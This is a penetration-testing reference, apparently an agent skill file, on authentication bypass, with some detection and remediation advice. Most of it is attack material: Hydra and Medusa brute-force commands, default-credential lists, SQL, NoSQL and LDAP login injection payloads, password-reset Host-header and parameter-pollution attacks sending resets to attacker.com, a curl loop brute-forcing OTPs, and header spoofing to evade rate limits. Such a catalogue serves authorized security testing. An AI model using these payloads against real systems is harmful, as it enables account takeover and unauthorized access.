# Authentication Bypass Knowledge Base

## Overview

Authentication bypass vulnerabilities allow attackers to gain unauthorized access to applications, user accounts, or administrative functions without valid credentials. These flaws arise from weak authentication mechanisms, logic errors, default credentials, or implementation mistakes.

- **OWASP Classification**: A07:2021 - Identification and Authentication Failures
- **Common Targets**: Login forms, password reset flows, MFA implementations, session management, API authentication
- **Severity**: High to Critical (CVSS 7.5-9.8)
- **Impact**: Unauthorized access, account takeover, privilege escalation, data breach

## Detection Methods

### Manual Testing

1. **Default credentials**: Test common username/password combinations
2. **Logic flaw testing**: Manipulate authentication flow parameters
3. **Session analysis**: Examine cookies and tokens for predictability
4. **Password reset abuse**: Test reset flow for weaknesses
5. **MFA bypass**: Test for MFA implementation gaps

### Automated Detection

```bash
# Hydra - brute force login
hydra -l admin -P /usr/share/wordlists/rockyou.txt http-post-form "http://target.com/login:user=^USER^&pass=^PASS^:Invalid credentials"

# Hydra - HTTP Basic Auth
hydra -l admin -P /usr/share/wordlists/rockyou.txt http-get://target.com/admin

# Medusa
medusa -h target.com -u admin -P /usr/share/wordlists/rockyou.txt -M http -m DIR:/admin

# Patator - HTTP POST form
patator http_fuzz url="http://target.com/login" method=POST body="user=admin&pass=FILE0" 0=/usr/share/wordlists/rockyou.txt -x ignore:fgrep="Invalid"

# Nuclei - default credentials
nuclei -u "http://target.com" -t default-logins/ -silent

# Check for credential stuffing with known leaked credentials
```

### Judgment Criteria

- Access granted with default or guessed credentials
- Authentication bypass via parameter manipulation
- Session tokens are predictable or reusable
- Password reset flow can be manipulated to reset other users' passwords
- MFA can be skipped or bypassed

## Exploitation Techniques

### Default Credentials

```
# Common default credentials to test
admin:admin
admin:password
admin:123456
admin:admin123
root:root
root:toor
test:test
guest:guest
user:user
administrator:administrator
admin:changeme
admin:
(empty username):(empty password)

# Product-specific defaults
# Apache Tomcat
tomcat:tomcat
manager:manager
admin:tomcat

# Jenkins
admin:admin

# Grafana
admin:admin

# phpMyAdmin
root:(empty)
root:root

# WordPress
admin:admin

# MongoDB
(no auth by default)

# Redis
(no auth by default)

# Elasticsearch
(no auth by default, or elastic:changeme)
```

### Authentication Logic Bypass

```
# Response manipulation
# 1. Capture failed login response
# 2. Change HTTP status from 401/403 to 200
# 3. Change JSON response: {"success":false} -> {"success":true}

# Parameter manipulation
POST /login
user=admin&pass=anything&role=admin
user=admin&pass=anything&isAdmin=true
user=admin&pass=anything&auth=1

# SQL injection in login
user=admin'--&pass=anything
user=admin' OR '1'='1'--&pass=anything
user=' OR 1=1--&pass=anything

# NoSQL injection in login
user=admin&pass[$ne]=wrongpassword
user=admin&pass[$regex]=.*
{"user":"admin","pass":{"$gt":""}}
{"user":{"$regex":"admin"},"pass":{"$ne":"invalid"}}

# LDAP injection
user=admin)(&)&pass=anything
user=*)(uid=admin)(&pass=anything
```

### Password Reset Bypass

```
# Host header injection
POST /reset-password HTTP/1.1
Host: attacker.com
Content-Type: application/x-www-form-urlencoded

email=victim@target.com
# Reset link sent to victim contains attacker.com domain

# Token manipulation
# Try modifying the reset token
# Try using expired tokens
# Try tokens from other accounts

# Parameter pollution
email=victim@target.com&email=attacker@attacker.com

# Change email in reset step 2
POST /reset-password/confirm
token=VALID_TOKEN&email=attacker@attacker.com&password=newpassword

# Race condition
# Send multiple reset requests, reuse the token before invalidation

# Predictable tokens
# Check if reset tokens are sequential, timestamp-based, or short
```

### Session Management Attacks

```
# Session fixation
# 1. Get a valid session ID from the target application
# 2. Force the victim to use that session ID (via URL or Set-Cookie)
# 3. After victim authenticates, use the same session ID

# Session prediction
# Collect multiple session tokens and analyze for patterns
# Tools: Burp Sequencer, custom scripts

# Cookie manipulation
# Decode base64 cookies and modify user roles
echo "dXNlcj1hZG1pbg==" | base64 -d  # user=admin
echo -n "user=admin;role=superadmin" | base64  # Modify and re-encode

# JWT manipulation (see JWT skill for details)
```

### MFA/2FA Bypass

```
# Direct page access (skip MFA step)
# After entering password, directly navigate to post-auth page
GET /dashboard  (instead of completing MFA)

# Response manipulation
# Change MFA verification response from fail to success

# Brute force OTP
# If OTP is 4-6 digits and no rate limiting:
for i in $(seq 0000 9999); do
  curl -s "http://target.com/verify-mfa" -d "otp=$i&session=SESSION_TOKEN"
done

# Null/empty OTP
otp=
otp=000000
otp=null

# Previous OTP reuse
# Try OTP codes from previous sessions

# Backup code brute force
# If backup codes are short, try brute force

# MFA status manipulation
POST /verify-mfa
mfa_verified=true
mfa_enabled=false

# Account recovery bypass
# Use "forgot password" to set new password, which may bypass MFA

# OAuth/social login bypass
# If application supports social login alongside MFA, social login may skip MFA
```

### OAuth/SSO Bypass

```
# Open redirect in OAuth callback
/callback?code=AUTH_CODE&redirect_uri=https://attacker.com

# Token theft via referrer
# If OAuth token is in URL, it may leak via Referer header

# State parameter missing/predictable
# CSRF attack on OAuth flow when state is not validated

# Scope manipulation
# Request additional scopes in authorization URL

# Account linking bypass
# Link attacker's OAuth account to victim's local account
```

### Registration/Account Bypass

```
# Admin registration
POST /register
username=admin2&password=test&role=admin

# Duplicate registration
# Register with existing username using case tricks
username=Admin  (vs admin)
username=admin%00  (null byte)
username=admin  (trailing space)
username=admin@target.com  (email as username)

# Email verification bypass
# 1. Register without verifying email
# 2. Check if unverified accounts have access to features
# 3. Try manipulating verification token

# Invitation-only bypass
# Try registration endpoint directly without invitation token
```

### Rate Limiting Bypass

```bash
# IP rotation
# Use X-Forwarded-For header
curl -H "X-Forwarded-For: 1.2.3.4" "http://target.com/login" -d "user=admin&pass=test1"
curl -H "X-Forwarded-For: 1.2.3.5" "http://target.com/login" -d "user=admin&pass=test2"

# Other IP headers to try
X-Real-IP: 1.2.3.4
X-Originating-IP: 1.2.3.4
X-Client-IP: 1.2.3.4
True-Client-IP: 1.2.3.4
Client-IP: 1.2.3.4
Forwarded: for=1.2.3.4

# Case variation in parameters
user=admin&pass=test
USER=admin&PASS=test
User=admin&Pass=test

# Add extra parameters
user=admin&pass=test&dummy=1
user=admin&pass=test&dummy=2

# Slow brute force with delays
# Distribute attempts over time to avoid detection
```

## Verification Methods

1. **Confirm access**: Verify you can access protected resources after bypass
2. **Check authorization level**: Determine what level of access was gained
3. **Test persistence**: Verify the bypass is reliable and reproducible
4. **Evidence collection**:
   - HTTP requests/responses showing bypass
   - Screenshots of authenticated pages
   - Default credentials that worked
   - Logic flow diagram showing bypass path

## Remediation Suggestions

### Quick Mitigations
- Change all default credentials immediately
- Implement account lockout after failed attempts (5-10 attempts)
- Enable MFA for all accounts, especially admin
- Implement rate limiting on authentication endpoints
- Log and alert on authentication anomalies

### Root Cause Fixes
- Implement strong password policies
- Use proven authentication frameworks (do not build custom auth)
- Enforce MFA with cryptographic verification (TOTP, FIDO2)
- Implement proper session management (random tokens, secure flags, expiry)
- Use parameterized queries in authentication logic
- Validate all authentication steps server-side
- Implement CSRF protection on login/logout forms
- Use secure password hashing (bcrypt, scrypt, Argon2)
- Regular credential rotation for service accounts
- Centralized authentication with SSO where possible
